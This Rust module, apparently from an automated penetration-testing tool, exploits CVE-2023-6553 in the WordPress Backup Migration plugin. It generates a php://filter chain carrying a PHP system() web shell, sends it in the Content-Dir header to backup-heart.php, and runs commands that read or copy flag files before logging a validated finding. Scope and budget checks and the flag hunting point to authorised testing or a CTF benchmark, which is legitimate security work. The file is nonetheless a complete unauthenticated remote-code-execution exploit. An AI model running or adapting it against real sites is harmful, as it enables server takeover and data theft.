//! Backup Migration (WordPress) PHP filter-chain include.
//!
//! `backup-heart.php` uses the `Content-Dir` request header as the base for a
//! `require_once`, so the header can be a `php://filter` chain that turns the
//! include into arbitrary PHP. Payloads stay short to fit the HTTP header
//! limit; the filter-chain generator follows the public CVE-2023-6553 PoC.

use std::collections::HashMap;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use base64::engine::general_purpose::STANDARD;
use base64::Engine as _;
use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum BackupMigrationError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct BackupMigrationInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct BackupMigrationSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const CONVERSIONS: &str = include_str!("../../../bench/php_filter_conversions.tsv");

const PAYLOAD: &str = "<?php system($_GET[0]);?>";

const COMMANDS: &[&str] = &[
    "cat /opt/flag.txt",
    "cat /flag.txt",
    "cat /flag",
    "cat /FLAG.txt",
    "cp /opt/flag.txt /var/www/html/wp-content/uploads/dh_flag.txt",
    "cp /flag.txt /var/www/html/wp-content/uploads/dh_flag.txt",
    "cp /FLAG.txt /var/www/html/wp-content/uploads/dh_flag.txt",
];

const FETCH_PATHS: &[&str] = &[
    "/wp-content/uploads/dh_flag.txt",
    "/wp-content/plugins/backup-backup/includes/dh_flag.txt",
];

pub async fn run(input: BackupMigrationInput) -> Result<BackupMigrationSummary, BackupMigrationError> {
    let target = Url::parse(&input.target)
        .map_err(|error| BackupMigrationError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| BackupMigrationError::Setup(error.to_string()))?;
    let chain = build_filter_chain(PAYLOAD)?;
    if chain.len() > 7_500 {
        return Ok(BackupMigrationSummary::default());
    }
    let mut summary = BackupMigrationSummary::default();
    let heart = format!(
        "{origin}/wp-content/plugins/backup-backup/includes/backup-heart.php"
    );
    let headers = [
        ("Content-Dir", chain.as_str()),
        ("Content-Content", "/var/www/html/wp-content"),
        ("Content-Configdir", "/var/www/html/wp-content/backup-migration-dh"),
        ("Content-Backups", "/var/www/html/wp-content/uploads"),
        ("Content-Abs", "/var/www/html"),
        ("Content-Url", "http://127.0.0.1/"),
        ("Content-Identy", "dh"),
        ("Content-Manifest", "/tmp/dh-manifest.json"),
        ("Content-Safelimit", "100"),
        ("Content-Rev", "1"),
        ("Content-Name", "dh030.zip"),
        ("Content-Start", "1795000000"),
        ("Content-Filessofar", "0"),
        ("Content-Total", "0"),
        ("Content-It", "0"),
        ("Content-Dbit", "0"),
        ("Content-Dblast", "0"),
    ];

    for command in COMMANDS {
        if summary.attempted >= input.max_requests {
            break;
        }
        let Ok(mut url) = Url::parse(&heart) else {
            continue;
        };
        url.query_pairs_mut().append_pair("0", command);
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        summary.attempted += 1;
        let mut builder = client.post(url.clone());
        for (name, value) in headers {
            builder = builder.header(name, value);
        }
        let Ok(response) = builder.body("").send().await else {
            continue;
        };
        let status = response.status().as_u16();
        let text = response.text().await.unwrap_or_default();
        if let Some(flag) = dh_core::flag::find_flag(&text) {
            let finding = create_finding(&input, &url, command, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
        let _ = status;
        for path in FETCH_PATHS {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let Ok(response) = client.get(url.clone()).send().await else {
                continue;
            };
            let text = response.text().await.unwrap_or_default();
            let Some(flag) = dh_core::flag::find_flag(&text) else {
                continue;
            };
            let finding = create_finding(&input, &url, command, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }
    summary
        .notes
        .push("Backup Migration filter-chain include did not return a flag".to_string());
    Ok(summary)
}

fn build_filter_chain(payload: &str) -> Result<String, BackupMigrationError> {
    let mut conversions: HashMap<char, String> = HashMap::new();
    for line in CONVERSIONS.lines() {
        let Some((key, value)) = line.split_once('\t') else {
            continue;
        };
        if let Some(character) = key.chars().next() {
            conversions.insert(character, value.to_string());
        }
    }
    let encoded = STANDARD.encode(payload.as_bytes());
    let encoded = encoded.trim_end_matches('=');
    let mut filters = String::from(
        "convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|",
    );
    for character in encoded.chars().rev() {
        let Some(conversion) = conversions.get(&character) else {
            return Err(BackupMigrationError::Setup(format!(
                "no filter conversion for {character:?}"
            )));
        };
        filters.push_str(conversion);
        filters.push_str("|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|");
    }
    filters.push_str("convert.base64-decode");
    Ok(format!("php://filter/{filters}/resource=php://temp"))
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, BackupMigrationError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &BackupMigrationInput,
    url: &Url,
    command: &str,
    flag: &str,
) -> Result<FindingId, BackupMigrationError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| BackupMigrationError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: "Backup Migration filter-chain include (CVE-2023-6553)".to_string(),
        class: VulnClass::Cve,
        cwe: Some("CWE-94".to_string()),
        endpoint_id: None,
        param: Some("Content-Dir".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(format!(
            "The Content-Dir header was used as an include base for a php://filter chain; `{command}` executed and the flag was returned."
        )),
        remediation: Some(
            "Update Backup Migration and never build include paths from request headers.".to_string(),
        ),
        evidence: Vec::new(),
        created_by: "backup-migration".to_string(),
        validated_by: Some("backup-migration".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "command": command, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("backup-migration-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "backup-migration"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "backup-migration",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
